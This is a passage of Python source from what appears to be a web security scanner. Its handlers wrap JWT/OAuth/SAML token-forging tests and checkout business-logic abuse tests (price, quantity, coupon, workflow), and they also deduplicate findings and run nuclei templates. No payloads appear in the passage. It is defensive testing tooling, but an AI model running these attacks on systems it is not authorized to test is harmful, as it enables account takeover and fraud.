                f"Only {', '.join(_FRAMEWORK_MAPS.keys())} are currently mapped.",
                {"framework": framework}, f"Use one of: {', '.join(_FRAMEWORK_MAPS.keys())}.",
            )],
            "statistics": _statistics([]),
            "execution_summary": {"framework": framework, "supported": False},
        }

    await _progress(progress_callback, "map-controls", 0.5)
    findings: List[Dict[str, Any]] = []
    mapped_count = 0
    for finding in input_findings:
        haystack = json.dumps(finding).lower()
        matched_controls: List[str] = []
        for keyword, controls in control_map.items():
            if keyword.lower() in haystack:
                matched_controls.extend(controls)
        if matched_controls:
            mapped_count += 1
            findings.append(_finding(
                "compliance-evidence-deep", f"control-evidence-{uuid.uuid4().hex[:8]}",
                f"{framework.upper()} evidence: {finding.get('title', finding.get('id', 'finding'))}",
                finding.get("severity", "medium"), "medium", "Compliance",
                f"Finding '{finding.get('title', finding.get('id'))}' maps to {framework.upper()} control(s): "
                f"{', '.join(sorted(set(matched_controls)))}.",
                {"framework": framework, "source_finding_id": finding.get("id"), "controls": sorted(set(matched_controls))},
                f"Address the underlying finding to satisfy {', '.join(sorted(set(matched_controls)))}.",
            ))

    await _progress(progress_callback, "split-exec-technical", 0.85)
    await _progress(progress_callback, "export-report", 0.95)

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {
            "framework": framework, "input_findings_count": len(input_findings),
            "mapped_findings_count": mapped_count, "unmapped_findings_count": len(input_findings) - mapped_count,
        },
    }


# ─────────────────────────── auth-attack-jwt-oauth-saml ───────────────────────────

def _severity_to_confidence_label(confidence: float) -> str:
    if confidence >= 0.85:
        return "high"
    if confidence >= 0.6:
        return "medium"
    return "low"


def _adapt_engine_finding(module_id: str, raw: Dict[str, Any]) -> Dict[str, Any]:
    """
    Adapt an attack_engine-style finding dict (vulnerability/endpoint/
    confidence/severity/evidence) into this file's normalized _finding()
    shape, so AuthAttackEngine/BusinessLogicEngine - which follow the
    attack_engine class convention (see csrf_engine.py) rather than
    p4_handlers.py's own raw-dict convention - can be surfaced through the
    scanner_modules catalog without duplicating their logic here.
    """
    evidence = raw.get("evidence") or {}
    description = evidence.get("description") or raw.get("vulnerability", "")
    remediation = evidence.get("remediation") or (
        "Review the flagged authentication/business-logic behavior and add explicit "
        "server-side validation rather than trusting the client-supplied value."
    )
    return _finding(
        module_id,
        f"{raw.get('vulnerability', 'finding')}-{evidence.get('technique', '')}",
        str(raw.get("vulnerability", "finding")).replace("_", " ").title(),
        str(raw.get("severity", "medium")),
        _severity_to_confidence_label(float(raw.get("confidence", 0.5))),
        module_id,
        str(description),
        {**evidence, "endpoint": raw.get("endpoint")},
        remediation,
    )


async def run_auth_attack_jwt_oauth_saml(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """
    Active JWT/OAuth/SAML attack testing, adapting AuthAttackEngine
    (siorf/attack_engine/auth_attack_engine.py) into the scanner_modules
    catalog. Every sub-test is opt-in based on which config fields the
    caller supplies (endpoint+sample_token for JWT, authorize_url+
    redirect_uri for OAuth, sso_endpoint+sample_assertion_xml for SAML) -
    at least one complete set is required, since this engine cannot guess
    which of the three protocols is in play.
    """
    from siorf.attack_engine.auth_attack_engine import AuthAttackEngine

    await _progress(progress_callback, "parse-sample-token-or-assertion", 0.1)
    engine = AuthAttackEngine(config={"jwt_public_key_pem": config.get("jwt_public_key_pem")})
    findings: List[Dict[str, Any]] = []
    tested: List[str] = []

    try:
        endpoint = config.get("endpoint") or target
        sample_token = config.get("sample_token")
        if endpoint and sample_token:
            await _progress(progress_callback, "forge-and-replay-variants", 0.3)
            tested.append("jwt")
            for raw in await engine.test_jwt(endpoint, sample_token):
                findings.append(_adapt_engine_finding("auth-attack-jwt-oauth-saml", raw))

        authorize_url = config.get("authorize_url")
        redirect_uri = config.get("redirect_uri")
        if authorize_url and redirect_uri:
            await _progress(progress_callback, "forge-and-replay-variants", 0.55)
            tested.append("oauth")
            for raw in await engine.test_oauth(authorize_url, redirect_uri):
                findings.append(_adapt_engine_finding("auth-attack-jwt-oauth-saml", raw))

        sso_endpoint = config.get("sso_endpoint")
        sample_assertion_xml = config.get("sample_assertion_xml")
        if sso_endpoint and sample_assertion_xml:
            await _progress(progress_callback, "forge-and-replay-variants", 0.8)
            tested.append("saml")
            for raw in await engine.test_saml(sso_endpoint, sample_assertion_xml):
                findings.append(_adapt_engine_finding("auth-attack-jwt-oauth-saml", raw))
    finally:
        await engine.cleanup()

    if not tested:
        raise ValueError(
            "auth-attack-jwt-oauth-saml requires at least one complete input set: "
            "(endpoint, sample_token) for JWT, (authorize_url, redirect_uri) for OAuth, "
            "or (sso_endpoint, sample_assertion_xml) for SAML"
        )

    await _progress(progress_callback, "compare-acceptance", 0.95)
    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"protocols_tested": tested},
    }


# ─────────────────────────── business-logic-abuse ───────────────────────────

async def run_business_logic_abuse(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """
    Template-driven business-logic abuse testing, adapting
    BusinessLogicEngine (siorf/attack_engine/business_logic_engine.py)
    into the scanner_modules catalog. Requires field_map to identify which
    request_template keys represent price/quantity/coupon - this engine
    does not guess field names.
    """
    from siorf.attack_engine.business_logic_engine import BusinessLogicEngine

    await _progress(progress_callback, "baseline-request", 0.1)
    engine = BusinessLogicEngine(config={})
    findings: List[Dict[str, Any]] = []
    tested: List[str] = []

    try:
        checkout_endpoint = config.get("checkout_endpoint") or target
        request_template = config.get("request_template") or {}
        field_map = config.get("field_map") or {}
        auth_header = config.get("auth_header")

        if checkout_endpoint and request_template and field_map.get("price"):
            await _progress(progress_callback, "apply-field-manipulation", 0.35)
            tested.append("price_manipulation")
            for raw in await engine.test_price_manipulation(checkout_endpoint, request_template, field_map, auth_header):
                findings.append(_adapt_engine_finding("business-logic-abuse", raw))

        if checkout_endpoint and request_template and field_map.get("quantity"):
            await _progress(progress_callback, "apply-field-manipulation", 0.55)
            tested.append("negative_quantity")
            for raw in await engine.test_negative_quantity(checkout_endpoint, request_template, field_map, auth_header):
                findings.append(_adapt_engine_finding("business-logic-abuse", raw))

        coupon_codes = config.get("coupon_codes")
        if checkout_endpoint and request_template and field_map.get("coupon") and isinstance(coupon_codes, list) and len(coupon_codes) >= 2:
            await _progress(progress_callback, "apply-field-manipulation", 0.7)
            tested.append("coupon_stacking")
            for raw in await engine.test_coupon_stacking(checkout_endpoint, request_template, field_map, coupon_codes, auth_header):
                findings.append(_adapt_engine_finding("business-logic-abuse", raw))

        workflow_steps = config.get("workflow_steps")
        if isinstance(workflow_steps, list) and len(workflow_steps) >= 2:
            await _progress(progress_callback, "apply-field-manipulation", 0.85)
            tested.append("workflow_skip")
            for raw in await engine.test_workflow_skip(workflow_steps, auth_header):
                findings.append(_adapt_engine_finding("business-logic-abuse", raw))
    finally:
        await engine.cleanup()

    if not tested:
        raise ValueError(
            "business-logic-abuse requires at least one complete input set: "
            "(checkout_endpoint, request_template, field_map.price|quantity|coupon) or "
            "workflow_steps (2+ ordered step URLs)"
        )

    await _progress(progress_callback, "compare-outcome", 0.95)
    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"tests_run": tested},
    }


# ─────────────────────────── finding-dedup ───────────────────────────

async def run_finding_dedup(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Deduplicates a supplied list of findings (e.g. aggregated from
    multiple scanner_modules runs against the same target) by a
    (endpoint-or-file, normalized-title) fingerprint, since overlapping
    modules (e.g. security-headers and tls-crypto both touching TLS/header
    evidence) can otherwise report the same underlying issue twice.

    No shared cross-module dedup utility existed in the codebase before
    this - the closest prior art was a private, one-off tuple-key pattern
    inside p1_handlers.py's dependency-reachability handler, generalized
    here into its own module. Input findings must be supplied via
    config.findings; this module does not itself run any scan.
    """
    await _progress(progress_callback, "select-findings", 0.1)
    input_findings = config.get("findings")
    if not isinstance(input_findings, list):
        raise ValueError("finding-dedup requires config.findings to be a list of finding dicts")

    await _progress(progress_callback, "compute-fingerprints", 0.4)
    seen: Dict[tuple, Dict[str, Any]] = {}
    duplicates_by_fingerprint: Dict[tuple, int] = {}

    for f in input_findings:
        evidence = f.get("evidence") or {}
        location = evidence.get("endpoint") or evidence.get("file") or evidence.get("target") or f.get("id", "")
        normalized_title = re.sub(r"[^a-z0-9]+", "-", str(f.get("title", "")).lower()).strip("-")
        fingerprint = (str(location).lower(), normalized_title)

        if fingerprint in seen:
            duplicates_by_fingerprint[fingerprint] = duplicates_by_fingerprint.get(fingerprint, 1) + 1
            existing = seen[fingerprint]
            severity_order = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}
            if severity_order.get(f.get("severity", "info"), 0) > severity_order.get(existing.get("severity", "info"), 0):
                seen[fingerprint] = f  # keep the higher-severity duplicate
        else:
            seen[fingerprint] = f

    await _progress(progress_callback, "merge-duplicates", 0.8)
    deduped = list(seen.values())
    duplicate_groups = [{"fingerprint": f"{fp[0]}::{fp[1]}", "duplicate_count": count + 1} for fp, count in duplicates_by_fingerprint.items()]

    findings: List[Dict[str, Any]] = [_finding(
        "finding-dedup", "dedup-summary",
        f"Deduplicated {len(input_findings)} finding(s) to {len(deduped)} unique finding(s)",
        "info", "high", "Reporting",
        f"Input contained {len(input_findings)} finding(s); after fingerprint-based deduplication "
        f"(endpoint/file + normalized title), {len(deduped)} unique finding(s) remain across "
        f"{len(duplicate_groups)} duplicate group(s).",
        {"input_count": len(input_findings), "output_count": len(deduped), "duplicate_groups": duplicate_groups},
        "Review the deduplicated finding set; no further action needed for this summary finding itself.",
    )]

    await _progress(progress_callback, "finalize", 0.95)

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {
            "input_count": len(input_findings), "deduped_count": len(deduped),
            "duplicate_groups_found": len(duplicate_groups), "deduped_findings": deduped,
        },
    }


async def run_nuclei_native_templates(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Execute real, git-synced nuclei-templates against the target.

    siorf/yaml_interpreter/rulepack_manager.py publishes any synced
    nuclei-schema YAML (id:/info:/http:) into storage/rulepacks/
    active_nuclei/ instead of discarding it (see that module's comment on
    _publish_siorf_yaml). This handler is the actual adapter that executes
    them - unlike "nuclei-compatible-runner" above, which only ever runs
    SIORF's own internal tests_yaml/ rules despite the name. Enable via
    SIORF_RULEPACK_SYNC_ENABLED=true with SIORF_RULEPACK_GIT_URLS pointed at
    a real template repo (e.g. github.com/projectdiscovery/nuclei-templates),
    then POST /api/v1/rulepacks/sync before this module has anything to run.
    """
    from siorf.scanner_modules import nuclei_native
    from siorf.yaml_interpreter.rulepack_manager import RulePackManager
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "discover-templates", 0.1)
    manager = RulePackManager(config=config.get("rulepack", {}))
    templates_dir = manager.active_dir_nuclei
    template_paths = nuclei_native.discover_templates(templates_dir)

    tags = [t.strip().lower() for t in (config.get("tags") or "").split(",") if t.strip()]
    max_templates = int(config.get("max_templates", 100))
    severity_filter = [s.strip().lower() for s in (config.get("severities") or "").split(",") if s.strip()]

    await _progress(progress_callback, "filter-templates", 0.25)
    selected: List[tuple] = []
    skipped_unsupported = 0
    for path in template_paths:
        try:
            template = nuclei_native.load_template(path)
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"nuclei_native: failed to parse {path}: {exc}")
            continue
        if tags and not (set(nuclei_native.template_tags(template)) & set(tags)):
            continue
        if severity_filter and nuclei_native.template_severity(template) not in severity_filter:
            continue
        if not nuclei_native.is_supported(template):
            skipped_unsupported += 1
            continue
        selected.append((path, template))
        if len(selected) >= max_templates:
            break

    await _progress(progress_callback, "execute-templates", 0.5)
    http_client = HTTPClient(config=config.get("http", {}))
    findings: List[Dict[str, Any]] = []
    executed = 0
    try:
        for path, template in selected:
            executed += 1
            try:
                match = await nuclei_native.evaluate_template(http_client, template, target)
            except Exception as exc:  # noqa: BLE001
                logger.debug(f"nuclei_native: execution failed for {path}: {exc}")
                continue
            if match:
                info = template.get("info") or {}
                severity = nuclei_native.template_severity(template)
                findings.append(_finding(
                    "nuclei-native-templates", str(template.get("id")),
                    str(info.get("name") or template.get("id")),
                    severity, "high", "Template Match (Real Nuclei Template)",
                    str(info.get("description") or f"Real nuclei template {template.get('id')} matched against {target}."),
                    {
                        "template_id": template.get("id"),
                        "template_path": str(path),
                        "reference": info.get("reference"),
                        **match,
                    },
                    "Review the matched template's reference links for the specific vulnerability or "
                    "misconfiguration it targets and remediate accordingly.",
                ))
    finally:
        await http_client.close()

    await _progress(progress_callback, "finalize", 0.95)
    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {
            "templates_available": len(template_paths),
            "templates_selected": len(selected),
            "templates_executed": executed,
            "templates_skipped_unsupported": skipped_unsupported,
            "templates_dir": str(templates_dir),
        },
    }


P4_HANDLERS: Dict[str, Callable[..., Awaitable[Dict[str, Any]]]] = {
    "nuclei-native-templates": run_nuclei_native_templates,
    "xxe-injection": run_xxe_injection,
    "insecure-deserialization": run_insecure_deserialization,
    "open-redirect": run_open_redirect,
    "path-traversal-lfi": run_path_traversal_lfi,
    "command-injection-deep": run_command_injection_deep,
    "http-parameter-pollution": run_http_parameter_pollution,
    "race-condition": run_race_condition,
    "auth-attack-jwt-oauth-saml": run_auth_attack_jwt_oauth_saml,
    "business-logic-abuse": run_business_logic_abuse,
    "password-reset-flow": run_password_reset_flow,
    "session-management": run_session_management,
    "shadow-api-discovery": run_shadow_api_discovery,
    "port-scan": run_port_scan,
    "dns-zone-transfer": run_dns_zone_transfer,
    "certificate-transparency-monitor": run_certificate_transparency_monitor,
    "dependency-confusion": run_dependency_confusion,
    "compliance-evidence-deep": run_compliance_evidence_deep,
    "finding-dedup": run_finding_dedup,
}
